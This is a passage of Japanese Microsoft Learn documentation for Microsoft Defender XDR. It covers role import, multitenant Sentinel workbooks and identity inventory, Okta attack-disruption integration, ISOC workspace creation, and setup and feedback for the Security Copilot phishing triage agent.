5. [ **ロール** ] ページで、インポートするロールのすべてまたは一部を [対象ロール] の一覧から選択します。 ロールのアクセス許可と割り当てを確認するには、ロール名を選択します。 以下のスクリーンショットは、ロールレビューペインの例を示しています。

    [Image: ロールのインポート シナリオのロール レビュー ウィンドウのスクリーンショット]
6. 詳細を確認し、[ **送信]** を選択してロールのインポートを完了します。

統合 RBAC の詳細については、「Microsoft Defender[統合ロールベースのアクセス制御](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-workbooks"} -->
## マルチテナント管理で Microsoft Sentinel ワークブックを使用する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-workbooks
- Summary: Microsoft Defender マルチテナント管理の統合リストから、複数のテナントにまたがる Microsoft Sentinel ワークブックを検索し開きます。

Microsoft Sentinelは、複数のテナントのワークブックを一つのページから管理・閲覧できます。 この記事では、統合されたリストからワークブックを見つけ、対応するテナントの Microsoft Defender ポータルで開く方法を示します。 始める前に、テナントアクセスおよびワークブックの利用可能性に関する前提条件を確認してください。

### 前提条件

マルチテナント管理でワークブックを使用する前に、次の前提条件を満たしていることを確認してください。

- Defender ポータルでMicrosoft Sentinelにアクセスします。 ​
- B2B/GDAP を使用して複数のテナントにアクセスします。
- ワークブックの集約ビューでは、1 つ以上のターゲット テナントで少なくとも 1 つのワークブックが利用可能である必要があります。

### ワークブックを開く​

マルチテナントポータルのワークブックページを開くには、以下の手順に従ってください。

1. 左側のナビゲーション ウィンドウで、[**Microsoft Sentinel**&gt;**Workbooks**] を選択します。 このページは、あなたのテナント全体にわたるすべてのワークブックの合計リストを示しています。

    [Image: ワークブックのホームページのスクリーンショット。]
2. 検索バーを使って、特定のワークブックを検索します。 必要に応じて、ワークブック内の複数のページをフィルターしたり閲覧したりできます。
3. 一覧から目的のワークブックを選択します。
4. **保存済みのブックを表示** を選択すると、対応するテナントの Defender ポータルで開きます。

    [Image: 保存済みワークブックの表示オプションのスクリーンショット。]

### マルチテナント管理におけるワークブックの制限事項

マルチテナント管理におけるワークブックの制限に注意してください:

- ワークブックのページからワークブックを編集・作成することはできません。 ​
- ワークブックのテンプレートは統合ビューには表示されません。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/multitenant-identities-inventory"} -->
## マルチテナント ID - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/multitenant-identities-inventory
- Summary: マルチテナント ID インベントリ

マルチテナント管理の **[ID]** ページを使用すると、テナントと ID をすばやく管理できます。

### ID インベントリ

[ID インベントリ] ページには、アクセスできる各テナント内のすべての ID が一覧表示されます。 ページは [Defender for Identity インベントリ](https://learn.microsoft.com/ja-jp/defender-for-identity/identity-inventory) に似ています。 **テナント名** の列とフィルターが追加されています。

ID インベントリ ページに移動するには、Microsoft Defender XDRのナビゲーション メニューで [**資産] &gt; [ID] を**選択します。

[Image: インベントリのスクリーンショット。]

ページの上部には、すべてのテナントで利用可能な次の ID 数が表示されます。

**Total**: ID の合計数。

**重要：** 重要な資産の数。

**無効:** 組織内のすべての無効な ID の総数。

**サービス：** オンプレミスとクラウドの両方のすべてのサービス アカウントの数。

この情報を使用すると、セキュリティ体制の改善のために ID の優先順位を付けることができます。

[高い特権を持つ ID] カードを使用すると、Microsoft Entra ID のセキュリティ管理者やグローバル管理者を含む、組織内のすべての重要なアカウントを Advanced hunting で調査できます。

ID リスト ビューをカスタマイズするために選択できるオプションがいくつかあります。 上部のナビゲーションでは、次の操作が可能です。

- 列を追加または削除します。
- フィルターの適用。
- 名前または完全な UPN、SID、およびオブジェクト ID で ID を検索します。
- 一覧を CSV ファイルにエクスポートします。
- 含まれているフィルターが構成されたリスト リンクをコピーします。

Note

ID リストを CSV ファイルにエクスポートすると、最大 5,000 個の ID が表示されます。

完全な ID の詳細を表示するには、一覧から特定の ID を選択します。 テナント ID とテナント名は、ID 側のパネルとページで使用できます。

[Image: ID に関するテナント詳細のスクリーンショット。]
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/okta-attack-disruption"} -->
## Microsoft Defender XDRでOktaで攻撃妨害アクションを有効にする - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/okta-attack-disruption
- Summary: OktaとMicrosoft Defender for Identity連携を設定し、Okta環境でMicrosoft Defender XDRの自動攻撃妨害アクションを有効にしてください。

Microsoft Defender XDRの[自動攻撃中断](https://learn.microsoft.com/ja-jp/defender-xdr/automatic-attack-disruption)機能は、脅威に自動的に対応することで、Okta が管理する ID を保護するのに役立ちます。 Okta によって管理される ID が侵害された場合、Defender XDRは Okta で修復アクションを直接実行して攻撃を封じ込め、横移動を制限し、全体的な影響を軽減できます。

この記事では、Microsoft Defender for IdentityでOkta統合を設定し、Okta環境での攻撃妨害アクションを有効にする方法について説明します。 開始する前に、前提条件を確認して、Okta 環境とMicrosoft環境が正しく構成されていることを確認します。

### 前提条件

以下の要件を満たしていることを確認してください:

#### Okta の要件

管理者権限を持つOktaアカウントが必要です。 また、開発者ライセンスやエンタープライズライセンスも必要です。

#### Microsoft の要件

続行する前に以下のステップを完了してください:

- Microsoft Sentinelの分析ワークスペースを統合セキュリティ運用ポータルに接続してください。
- Microsoft Sentinel 用の Okta コネクタをデプロイして有効化します。

注:

パブリック プレビュー中は、Okta シングル サインイン コネクタのみがサポートされます。

### 手順 1: Okta 統合を作成する

管理者特権を持つ Okta アカウントから統合を作成するには、次の手順に従います。

1. [Oktaドメインを見つける](https://developer.okta.com/docs/guides/find-your-domain/main/#find-your-okta-domain)
2. [Okta API キーを作成する](https://help.okta.com/en-us/content/topics/security/api.htm#create-okta-api-token)

    - トークンのフレンドリ名を指定する
    - 生成されたトークン値は、Defenderポータルで統合プロファイルを作成する際に後で使えるように必ず保管してください。

注:

このトークンは、Okta 環境への接続とアクションの実行を許可するシークレットです。 値を共有したり、表示またはパブリックの場所に保存したりしないでください。

### 手順 2: Defender ポータルから統合を作成する

Defender ポータルで統合を作成するには、次の手順に従います。

1. [Defender ポータル](https://security.microsoft.com/)にログインする
2. 注:

    [Microsoft Defender ポータル](https://security.microsoft.com/)で自動化ページを開くには、パッケージのパスを使用してください:

    - DefenderポータルのMicrosoft Sentinelでは、**Microsoft Sentinel**&gt;**Configuration**&gt;**Automation**。
    - ISOC のメイン ナビゲーション メニューにおいて: **自動化**。
3. [ **統合プロファイル** ] タブで、[ **+作成** ] を選択して新しい統合を作成します。

    [Image: 自動化ページの [統合プロファイル] タブのスクリーンショット。[作成] ボタンが強調表示されています。]
4. 次の値を入力し、[ **作成**] を選択します。

    1. **統合名**
    2. **Description**
    3. **基本 API URL**: `https://`で始まる完全な Okta ドメインを入力してください。
    4. **認証方法**: API キーを選択する

        1. **APIキー名**
        2. **API キー**: `SSWS <API-Key>`を入力し、 `<API-Key>` を Okta で生成した API トークンの値に置き換えます。 `SSWS`と API キーの間にはスペースが必要です。 詳細については、[API キーの使用法に関する Okta ドキュメントを参照してください](https://developer.okta.com/docs/reference/core-okta-api/#authentication)。
        3. **APIキー識別子**: 空のままにする
        4. ヘッダー スイッチ **で SPI キーの送信を** 有効にします。

    [Image: 統合名、説明、ベースAPI URL、認証方法のフィールドを含む統合詳細フォームのスクリーンショット。]
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/onboard-isoc-workspace"} -->
## Microsoft DefenderポータルでISOCワークスペースを作成する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/onboard-isoc-workspace
- Summary: Microsoft Defenderポータルで、統合セキュリティオペレーションセンター(ISOC)機能に対応し、ワークスペースを必要とするISOCワークスペースの作成方法を学びましょう。

この手順を使って、ワークスペースを必要とする機能のためにMicrosoft Defenderポータル内で統合セキュリティオペレーションセンター(ISOC)ワークスペースを作成します。

始める前に、[Microsoft DefenderのISOC](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)で適格性とワークスペース要件を確認しましょう。

ISOCワークスペースは、Azure Log Analyticsワークスペースと同じデータレジデンシーおよび保持動作に従っています。 詳細については、以下を参照してください:

- [Microsoft Sentinel での地域的可用性とデータ所在地](https://learn.microsoft.com/ja-jp/azure/sentinel/geographical-availability-data-residency#data-storage-location)。
- [Log Analytics ワークスペースでデータ保持を管理する](https://learn.microsoft.com/ja-jp/azure/azure-monitor/logs/data-retention-configure#configure-the-default-analytics-retention-period-of-analytics-tables)。

### 前提条件

開始する前に、次の要件が満たされていることを確認します。

- お客様のテナントは[ISOC の対象です](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)。
- アクティブなAzure サブスクリプションがある。
- Microsoft Entra IDには**セキュリティ管理者**ロールがあります。
- Azureサブスクリプションには以下のいずれかの権限設定があります:
    - 無条件の**所有者**。
    - **ユーザーアクセス管理者**および**Microsoft Sentinelコントリビューター**。

### ISOCワークスペースを作成する

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. セットアップ&設定設定Microsoft SentinelSIEMワークスペースに行ってください。
3. **+ ワークスペースの作成** を選択します。
4. **サブスクリプション** で、ワークスペースを作成する Azure サブスクリプションを選択します。

    [Image: ISOC ワークスペースのサブスクリプションとワークスペースの詳細を表示した [接続ワークスペースを設定する] ダイアログのスクリーンショット。]

    ポータルは選択したサブスクリプションに必要な権限があるかどうかを確認します。
5. 権限チェックに成功したら、ワークスペースの詳細を確認しましょう。

    このセットアップはリソースグループ、ワークスペース、リージョンの値を提供します。
6. ワークスペース設定を変更するには、 **ワークスペースの詳細**の横にある編集アイコンを選択してください。
7. リソースグループ、ワークスペース名、リージョン、タグは必要に応じて更新してください。
8. **接続**を選択します。

Defenderポータルは必要なAzureリソースを作成し、新しいワークスペースをDefenderポータルに接続します。

プロビジョニングには数分かかることがあります。 プロビジョニング中、セットアップは以下の状態を示します:

- **リソースの作成** - 必要な Azure リソースが展開されています。
- **ワークスペースの接続** - 新しく作成されたワークスペースが Defender ポータルに接続されます。

プロビジョニングが完了すると、確認ダイアログが表示され、 **ワークスペースがSIEMワークスペースの** ページに表示されます。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/phishing-triage-agent"} -->
## Microsoft Defender における Microsoft Security Copilot のフィッシング トリアージ エージェント - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/phishing-triage-agent
- Summary: Microsoft Defenderの Security Copilot フィッシング トリアージ エージェントが AI を使用して、ユーザーから報告されたフィッシングメールのトリアージと分類、エージェントのセットアップ、フィードバックの提供、パフォーマンスの監視を行う方法について説明します。

注:

フィッシングトリアージエージェントは[、セキュリティアラートトリアージエージェント](https://learn.microsoft.com/ja-jp/defender-xdr/security-alert-triage-agent)と同じエージェントであり、ID とクラウドアラートのサブセットから始まり、Microsoft Defenderのアラートのより広範なセットをトリアージするように拡張されています。 これらの拡張された機能は現在プレビュー段階です。 サポートされているアラートのセットは、時間の経過と同時に増加することが予想されます。

フィッシングは、サイバー攻撃の最も一般的なエントリ ポイントの 1 つであり、セキュリティ オペレーション センター (SOC) チームの永続的な運用上の負担です。 アナリストは、慎重なレビューとトリアージを必要とするユーザーから報告された疑わしいメールの継続的なストリームに直面しています。 大規模に、このボリュームは応答を遅くし、アナリストの時間を消費し、本物の脅威が見逃されるリスクを高めます。

Microsoft Defenderのフィッシングトリアージ エージェントは、セキュリティ チームがユーザーが報告したフィッシングメールのトリアージと分類をスケーリングし、反復的な調査作業を減らし、対応を加速するのに役立つ AI エージェントです。

フィッシング トリアージ エージェントは、大規模な言語モデル (LLM) ベースの分析を使用して、報告されたメールを評価し、意図を判断し、各提出を実際の脅威または誤検知として分類します。 エージェントは、静的ルールや定義済みの入力に依存するのではなく、コンテキスト推論を適用して、送信を動的かつ大規模に評価します。

エージェントは、誤ったアラームを除外することで、アナリストは、確認された脅威と影響の大きい調査 (効率の向上、検出の加速、organizationの全体的なセキュリティ体制の強化) に焦点を当てることができます。

フィッシング トリアージ エージェントのデモについては、次のビデオをご覧ください。

### エージェントのしくみ

フィッシング トリアージ エージェントは、ユーザーが送信したフィッシング インシデントを分類してトリアージすることで、セキュリティ運用チームの効率を高める、Microsoft DefenderのSecurity Copilot [エージェント](https://learn.microsoft.com/ja-jp/copilot/security/agents-overview)です。 エージェントの主な機能は次のとおりです。

- **自律的なトリアージ:** 高度 AI ツールを用いて高度な評価を行い、提出物が本物の脅威か誤報かを段階的に人間の入力やコードなしで判断します。
- **透明な根拠:** 分類評決の根拠を自然言語で明確に示し、結論の根拠やそれに至るための証拠を詳細に示します。 また、推論プロセスを視覚的に表現することもできます。
- **フィードバックに基づく学習:** アナリストは分類結果についてフィードバックを提供できます。 時間の経過とともに、このフィードバックはエージェントの動作を改善し、組織のコンテキストをより適切に反映し、手動によるフォローアップを減らすのに役立ちます。

フィッシング詐欺の試行を調査するために、エージェントはMicrosoft DefenderとMicrosoft Security Copilot機能の組み合わせを使用し、新しい検出手法と統合が利用可能になると継続的に進化する一連のセキュリティ ツールを使用します。 現在の例は次のとおりです。

- **メール内容分析** – メール本文の疑わしいパターンや兆候を検出します。
- **ファイルおよびURLデトネーション** – Microsoftのディープ分析ツールを用いて、潜在的に悪意のあるファイルやリンクを安全に実行・解析します。
- **スクリーンショット分析** – メール、URL、サポートされているファイル形式のビジュアル コンテンツをレビューします。
- **脅威インテリジェンスツール** – Microsoft Threat Intelligence フィードを使用して、より充実した検出コンテキストを提供します。
- **データソースを横断した高度なハンティング** – 利用可能なすべてのセキュリティデータソースのシグナルを相関させ、不審な活動を文脈化し、情報に基づいた調査判断を促します。

### 前提条件

環境内でフィッシング トリアージ エージェントを実行するには、次のものが必要です。

| コンポーネント | 詳細 |
| --- | --- |
| 製品 | - セキュリティ コンピューティング ユニット (SCU) での Security Copilot とプロビジョニング容量。 [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot)を参照するか、[Microsoft Security Copilot インクルージョン モデル](https://learn.microsoft.com/ja-jp/copilot/security/security-copilot-inclusion)の一部として SCU を利用できるかどうかを確認してください - Microsoft Defender for Office 365 Plan 2 が展開されている場合 |
| Microsoft Defender必要な機能 | - Defender for Office 365 に対して有効になっている、統一されたロールベースのアクセス制御 (URBAC)。 詳細については、「 URBAC 設定のアクティブ化 」を参照してください。 - [**ユーザー報告設定**]で [ **Outlook で報告されたメッセージを監視**] を有効にします。 詳細については、「ユーザーが報告した設定」を参照してください - **ユーザーがマルウェアまたはフィッシングとして報告Email**アラート ポリシーを有効にする必要があります。 詳細については、「[Microsoft Defender ポータルのアラート ポリシー](https://learn.microsoft.com/ja-jp/defender-xdr/alert-policies)」を参照してください。 |
| プラグイン | フィッシングトリアージエージェントは、次のSecurity Copilotプラグインを自動的にアクティブ化します。 - Microsoft Defender XDR- Microsoft 脅威インテリジェンス- フィッシングトリアージエージェント |
| アラートチューニングルール | フィッシングトリアージエージェントは、 [アラートチューニング](https://learn.microsoft.com/ja-jp/defender-xdr/alert-tuning)によって解決されるアラートをトリアージしません。 **自動解決 - ユーザーによってマルウェアまたはフィッシングとして報告されたメール**の組み込みのアラート チューニング ルールと、このアラートを解決するすべてのカスタム チューニング ルールを無効にしてください。 |

#### URBAC 設定をアクティブにする

Microsoft Defender XDR設定で Defender for Office 365 ワークロードをアクティブ化します。

[Image: 統合ロールベースのアクセス制御を有効化する [Active Active for Office 365] ページのスクリーンショットで、フィッシング トリアージ エージェントで有効化が必要な Defender for Office 365 のトグルが表示されます。]

詳細については、「[Microsoft Defender XDR設定でワークロードをアクティブ化する](https://learn.microsoft.com/ja-jp/defender-xdr/activate-defender-rbac#activate-in-microsoft-defender-xdr-settings)」を参照してください。

#### ユーザーが報告した設定を構成する

**Outlook で報告されたメッセージの監視**を有効にして、ユーザーが Microsoft Outlook で悪意のある可能性のあるメッセージを報告する方法を定義し、[**報告されたメッセージの送信先**] オプションのいずれかを選択します。

[Image: [レポートのOutlook] ボタンと報告されたメッセージの送信先の構成を示す [ユーザーから報告された設定] ページのスクリーンショット。]

詳細については、「[Microsoft Defender ポータルを使用してユーザーが報告した設定を構成する](https://learn.microsoft.com/ja-jp/defender-office-365/submissions-user-reported-messages-custom-mailbox)」を参照してください。

サードパーティのメール報告ツールを使用している場合は、「[サードパーティ報告ツールのオプション](https://learn.microsoft.com/ja-jp/defender-office-365/submissions-user-reported-messages-custom-mailbox)」を確認し、ベンダーが報告メッセージを Microsoft Defender と統合するオプションを確認してください。

#### アラート ポリシーを有効にする

フィッシング トリアージ エージェントは、**ユーザーによってマルウェアまたはフィッシングとして報告された種類のアラートEmail**含むフィッシング インシデントに対処します。 対応するアラート ポリシーが有効になっていることを確認します。 詳細については、[Microsoft Defender ポータルのアラート ポリシー](https://learn.microsoft.com/ja-jp/defender-xdr/alert-policies)に関するページを参照してください。

重要

フィッシングトリアージエージェントは、アラートチューニングによって解決された [アラート](https://learn.microsoft.com/ja-jp/defender-xdr/alert-tuning)をトリアージしません。 **自動解決 - ユーザーによってマルウェアまたはフィッシングとして報告されたメール**の組み込みのアラート チューニング ルールと、このアラートを解決するすべてのカスタム チューニング ルールを無効にしてください。

### 必要なアクセス許可

次の表は、Defender ポータルでフィッシングトリアージ エージェントに関連するさまざまなアクションを実行するために必要なアクセス許可の概要を示しています。

| **ユーザー操作** | **許可が必要です** |
| --- | --- |
| エージェントの結果を表示し、フィードバックを通じてエージェントを教える | フィッシング トリアージ エージェントに必要なアクセス許可で説明されているとおり、エージェントと同等以上のアクセス許可。 |
| エージェントの設定を表示する | Defender ポータルの**セキュリティ オペレーション** アクセス許可グループの**Security Copilot (読み取り)** および **セキュリティ データの基礎 (読み取り)**または Microsoft Entra ID における**セキュリティ管理者** |
| フィードバック ページを表示する | Defender ポータルの**セキュリティ オペレーション** アクセス許可グループの**Security Copilot (読み取り)**、**セキュリティ データの基礎 (読み取り)**、および **Email & コラボレーション メタデータ (読み取り)**または Microsoft Entra ID における**セキュリティ管理者** |
| エージェント設定の管理 (エージェントの設定、一時停止、削除、エージェント ID の管理) | Microsoft Entra ID における**セキュリティ管理者** |
| フィードバックを拒否する | Microsoft Entra ID における**セキュリティ管理者** |

Defenderポータルにおける統一RBACの詳細については、「[Microsoft Defender Unified Role-based Access Control (RBAC)](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)」をご覧ください。

### フィッシングトリアージエージェントを設定する

フィッシング トリアージ エージェントに必要なアクセス許可があり、フィッシング トリアージ エージェントのすべての前提条件が満たされていることを確認してから、エージェントを設定します。

#### セットアップを開始する

次の 2 つの方法のいずれかでフィッシング トリアージ エージェントのセットアップ ウィザードを開きます。

- Microsoft Defenderでの [AI エージェントのデプロイ](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-agents-defender#discover-and-deploy-agents-in-the-microsoft-defender-portal)に関するページで説明されているように、Microsoft Defender ポータルの Security Store から。
- Microsoft Defender ポータルの **Incidents** キューで、[エージェントのセットアップ] を選択**します**。

    [Image: フィッシング・トリアージカードで「エージェントの設定」がハイライトされているインシデントキューのスクリーンショット。]

「エージェントの ID とアクセス許可の割り当て」の説明に従って、セットアップ ウィザードの手順に従います。

#### エージェントの ID とアクセス許可を割り当てる

セットアップ ウィザードでは、エージェントに ID とその作業に必要なアクセス許可を割り当てる手順について説明します。

##### ID を割り当てる

エージェントが動作するには ID が必要です。 ウィザードでは、2 つの ID の種類のいずれかを選択するように求められます。

[Image: フィッシング トリアージ エージェント セットアップ ウィザードの [新しい ID の選択] 画面のスクリーンショット。]

選択：

- **新しいエージェントIDの作成(推奨)** - 新しいMicrosoft Entra エージェント IDを自動的に作成します。 Microsoft Entraは、AI エージェント専用のエージェント ID を作成します。 エージェント ID を使用すると、アクセススコープが設定され、セキュリティで保護され、管理が容易になります。 詳細については、「 [エージェント ID とは」を](https://learn.microsoft.com/ja-jp/entra/agent-id/identity-platform/what-is-agent-id)参照してください。

    または
- **既存のユーザーアカウントを設定** - 既存のユーザーアカウントをエージェントIDとして割り当てます。 エージェントは、ユーザー アカウントのアクセスとアクセス許可を継承します。 この ID オプションを使用するには、自分で ID を作成し、エージェントがセットアップする前に 必要なアクセス許可を 割り当てる必要があります。 ユーザー アカウントの作成については、「 [新しいユーザーの作成](https://learn.microsoft.com/ja-jp/entra/fundamentals/how-to-create-delete-users#create-a-new-user)」を参照してください。

    エージェントをアカウントに接続する場合は、アカウントの有効期限を長く設定し、その認証状態を注意深く監視して、エージェントの継続的な操作を確実に行うことをお勧めします。 認証の有効期限が切れた場合、エージェントは更新されるまで機能を停止します。

    エージェントの指定されたユーザー ID は、長期的なバックグラウンド操作をサポートしていないため、PIM または TAP と互換性がありません。

    ヒント

    エージェントに最低限必要なアクセス許可を持つ専用 ID アカウントを使用します。 アカウントを作成するときは、*フィッシング トリアージ エージェント*などの個別の表示名を割り当てて、Microsoft Defender ポータルで簡単に識別できます。

    **Security Copilot の条件付きアクセスポリシーを設定し**、エージェントがそのために作成されたユーザーアカウントに基づいて動作できるようにします。 詳細については、「[Microsoft Security Copilotの条件付きアクセス ポリシーのトラブルシューティング](https://learn.microsoft.com/ja-jp/entra/identity/conditional-access/troubleshoot-security-copilot-policies)」を参照してください。

注:

「エージェントの ID とロールを変更する」の説明に従って、セットアップ後に エージェント ID を変更できます。

##### アクセス許可の割り当て

[最小特権の原則に](https://learn.microsoft.com/ja-jp/entra/identity-platform/secure-least-privileged-access)合わせて、フィッシングトリアージ エージェントがタスクを実行するために必要なアクセス許可のみをエージェント ID に割り当てることをお勧めします。

- エージェント ID を使用する場合、ドロップダウンには、組織内でエージェントに必要な権限を持つロールのみが表示されます。 organizationで既存のロールを選択するか、適切なロールがまだ設定されていない場合は、必要なアクセス許可を持つ新しいロールを自動的に作成します。

    [Image: フィッシング トリアージ エージェント設定ウィザードの「新しいエージェント ID 作成」画面のスクリーンショット。]
- 既存のユーザー アカウントを使用する場合は、セットアップ時にエージェント ID を割り当てる前に、 フィッシング トリアージ エージェントに必要なアクセス許可 をその ID に割り当てる必要があります。セットアップ ウィザードではこれを行うことはできません。

    [Image: フィッシング トリアージ エージェント設定ウィザードの「既存ユーザーと接続」画面のスクリーンショット]

###### フィッシング トリアージ エージェントに必要なアクセス許可

エージェント ID には、電子メールへのアクセス、コンテンツの分析、アラートの管理に、次のアクセス許可が必要です。

- **セキュリティ データの基本 (読み取り):** アラートやインシデントなどの基本的なセキュリティ データにアクセスするために使用されます。
- **アラート(管理):** アラートを分類し、その状態を監視し、アラート状態の上書きを防ぐために使用されます。
- **Security Copilot(読み):**Security Copilot の機能にアクセスするために使用されます。
- **Email およびコラボレーション メタデータ (読み取り):** ユーザー報告メールのメタデータにアクセスするために使用されます。
- **メールおよびコラボレーションコンテンツ:アラートに関連するメール(読み取り):** 分析に必要なユーザー報告メールの内容を読むために使用されます。 この制限付きアクセス許可により、エージェントは、すべてのメールではなく、アラートに関連付けられている電子メールにのみアクセスできます。

これらのアクセス許可は、[ **セキュリティ操作** のアクセス許可] グループにあります。

[Image: フィッシング トリアージに必要な権限のスクリーンショット]

Office 365 データ ソースのMicrosoft Defenderへのアクセス権をエージェントに付与してください。

[Image: フィッシングトリアージに必要なデータソースのスクリーンショット]

ロールを作成するには:

1. 関連する Defender ワークロードがアクティブ化されていることを確認して、エージェントが包括的なコンテキストでアラートを効果的に分析できるようにします。 [「URBAC 設定のアクティブ化」](https://learn.microsoft.com/ja-jp/defender-xdr/activate-defender-rbac)の手順に従います。
2. 必要な権限を持つ[ロールを作成する](https://learn.microsoft.com/ja-jp/defender-xdr/create-custom-rbac-roles#create-a-custom-role)か、これらの権限を持つ既存ロールをエージェントに割り当てます。
3. エージェントにロールを割り当てます。 Office 365 データ ソースのMicrosoft Defenderへのアクセス権をエージェントに付与してください。

重要

エージェントにアクセス許可を割り当てた後、エージェントを監視するユーザー グループに、そのアクティビティと出力を監視するための同等以上のアクセス許可があることを確認します。 これを行うには、ユーザー グループのアクセス許可を、Microsoft Defender ポータルの [アクセス許可] ページでエージェントと比較します。

### フィッシング トリアージ エージェントを使用してインシデント対応を強化する

エージェントは、セキュリティ チームが、組織が毎日受信する疑わしいメールの膨大な量を管理できるように設計されています。 SOC チームの力乗数として機能するエージェントは、時間のかかるトリアージ タスクをオフロードし、アラートの疲労を軽減し、真のフィッシングの脅威を自律的に識別することでインシデント対応を促進します。 これにより、アナリストはノイズをカットし、本当に重要な脅威に注意を集中できます。

#### エージェントのトリガーとフロー

完全に設定して実行すると、フィッシングトリアージ エージェントは、ユーザーが疑わしいフィッシングメールを報告し、アラートが作成されたときに自動的にトリガーされます。 エージェントは、高度な AI ツールとorganizationのコンテキストを使用してアラートを自律的に分析し、関連する脅威が悪意のある脅威か誤報かを判断します。

アラートが誤報と判断された場合、エージェントは誤検知として分類し、それに応じて解決します。 アラートが悪意があると見なされた場合、アラートは True Positive として分類され、関連するインシデントの状態は、アナリストが調査してさらなるアクションを実行するために開いたまま進行中です。

エージェントは、処理するすべてのアラートについて、その判定の詳細な説明を提供します。透明性を高め、対応するインシデントに対するアナリストの信頼度を高めます。

#### エージェントとの共同作業

透明性を維持するために、エージェントはトリアージ プロセス中にインシデント フィールドを定期的に更新します。 トリアージが開始されると、エージェントはアラートを自身に割り当てます。 エージェントは、そのインシデント内のすべてのアラートにアクセスできる場合にのみ、対応するインシデントに **エージェント** タグを追加できます。 アナリストは、インシデント キューをフィルター処理して、エージェントによってタグ付けされたインシデントのみを表示できるため、監視と優先順位付けが簡素化されます。

重要

エージェントがインシデント内のすべてのアラートにアクセスできない場合、インシデントにはタグが付けられません。 エージェントのアクティビティもインシデント ページに表示されません。 フィッシング トリアージ エージェント ページでエージェントの実行履歴を引き続き確認できます。

この問題を解決するには、エージェントの ID に割り当てられているアクセス許可を更新して、インシデント内のすべてのアラートにアクセスできるようにします。

ヒント

また、フィッシング トリアージ エージェントに割り当てた ID の名前を使用してインシデント キューをフィルター処理して、エージェントがアクティブに作業しているインシデントを確認することもできます。

アラートが真のフィッシングの脅威として識別されると、フィッシング トリアージ エージェントによって真陽性としてマークされます。 これにより、アナリストは、確認されたフィッシングの脅威に優先順位を付け、より迅速に対応できます。 これらのアラートに明確なフラグを設定すると、アナリストはキューを簡単にフィルター処理して検証済みの脅威に集中できるため、キューが大幅に削減され、誤検知による並べ替えに費やす時間を最小限に抑えることができます。 これにより、彼らは最も重要な場所に彼らの努力を集中することができます。

[Image: フィッシングトリアージエージェントタグでフィルタリングされたインシデントキューのスクリーンショット]

#### フィッシングトリアージの透明性と説明性

フィッシングトリアージエージェントは、各決定の *理由* と *方法* を明確に説明するために構築されています。 処理するアラートごとに、プレーン テキストで詳細な説明と、意思決定ワークフローの完全なグラフィカル表現が提供されます。 このレベルの透明性により、アナリストは、フィッシングトリアージ プロセスで手動の手順を繰り返すのではなく、結果をすばやく解釈し、エージェントの出力に対する信頼を構築し、情報に基づいた意思決定に時間を集中できます。

エージェントの結果を確認するには、次の手順に従います。

1. インシデント キューからインシデントを選択します。
2. インシデント ページで、[ガイド付き応答トリアージ] セクションの [Copilot] または [タスク] サイド パネルで[フィッシング トリアージ エージェント] カードを探します。 タスクは完了としてマークされ、エージェントに割り当てられます。 このカードには、分類に基づくエージェントの判定が表示され、その判断の根拠となった有罪を示す重要な証拠が強調表示されます。

    [Image: フィッシングトリアージエージェントカードが強調表示されたインシデントページのスクリーンショット]
3. [ **その他のアクション** ] 省略記号を選択すると、アラートの詳細を表示したり、エージェントの分類の詳細をクリップボードにコピーしたり、フィードバックを管理したりできます。

    [Image: フィッシングトリアージエージェントカード内の「その他のアクション」オプションを強調表示するスクリーンショット]
4. エージェントが分類に到達する前に実行した手順を表示するには、[フィッシング トリアージ エージェント] カードで [**エージェント アクティビティの表示**] を選択します。 これは、エージェントの最終的な分類の背後にあるロジックを示しています。

    [Image: エージェントのアクティビティペインを強調表示するスクリーンショット。]

### フィードバックを通じてエージェントにorganizationのコンテキストを教える

フィッシングトリアージエージェントは、organizationのニーズに合わせたフィードバックに基づいて意思決定を継続的に改善します。 アナリストは、複雑な構成を必要とせず、プレーンで自然な言語で入力を提供できるため、エージェントの動作を簡単にガイドして形成できます。 このフィードバックはエージェントのメモリに格納されるため、organizationがフィッシングの脅威を解釈して分類する方法に適応できます。 時間の経過とともに、この適応によって、チームが主導権を握ったまま、今後のアラートのトリアージにおけるエージェントの精度と有効性が向上します。

フィードバックを提供し、エージェントに教えるために、次の手順に従います。

1. インシデント ページで、[ガイド付き応答トリアージ] セクションの [Copilot] または [タスク] サイド パネルで[フィッシング トリアージ エージェント] カードを探します。
2. カードのタイトルとコンテンツに表示されるエージェントの分類と推論を確認します。 決定がorganizationの分類基準と一致しない場合は、[**分類の変更**] を選択します。 または、[アラート] タブから特定のアラートを選択し、[ **アラート** の **管理**] を選択して分類を更新することもできます。

    [Image: フィッシング トリアージ エージェント カードの「分類の変更」オプションを強調表示するスクリーンショット]
3. [ **アラートの管理** ] ウィンドウで、[分類] ドロップダウン メニューから新しい **分類** を選択します。 次に、[この分類を変更した理由] フィールドに入力して **、変更の理由を** 指定します。 この手順では、監査のみを目的としてフィードバック管理ページに入力を記録します。 [このフィードバックを使用してエージェントを教える] を明示的に選択するまで、 **エージェントはこのフィードバックを使用して意思決定を**改善しません。 エージェントの指導にこのフィードバックを使用しないことを選択した場合は、[ **保存]** を選択できます。これは、エージェントのメモリに挿入せずにフィードバックのみを監査します。

    [Image: [アラートの管理] ウィンドウの [分類] フィールドと [フィードバック] フィールドが強調表示されているスクリーンショット]
